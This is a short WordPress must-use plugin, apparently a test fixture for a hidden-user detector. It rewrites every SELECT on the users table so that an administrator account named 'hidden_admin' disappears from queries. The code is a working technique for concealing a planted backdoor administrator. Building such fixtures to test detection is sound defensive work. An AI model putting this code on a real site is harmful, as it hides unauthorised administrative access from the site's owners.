<?php
/**
 * TEST ONLY. Never put this on a real website.
 *
 * Copy into wp-content/mu-plugins/ alongside hide-test-admin.php. It rewrites
 * the SQL WordPress runs, so "hidden_admin" is left out of direct reads of the
 * users table too. Hidden User Check should still find the account.
 */

add_filter(
	'query',
	function ( $sql ) {
		if ( ! preg_match( '/^\s*SELECT/i', $sql ) ) {
			return $sql;
		}
		return preg_replace(
			'/FROM `(\w*users)`/',
			"FROM ( SELECT * FROM `$1` WHERE user_login != 'hidden_admin' ) AS `$1`",
			$sql
		);
	}
);
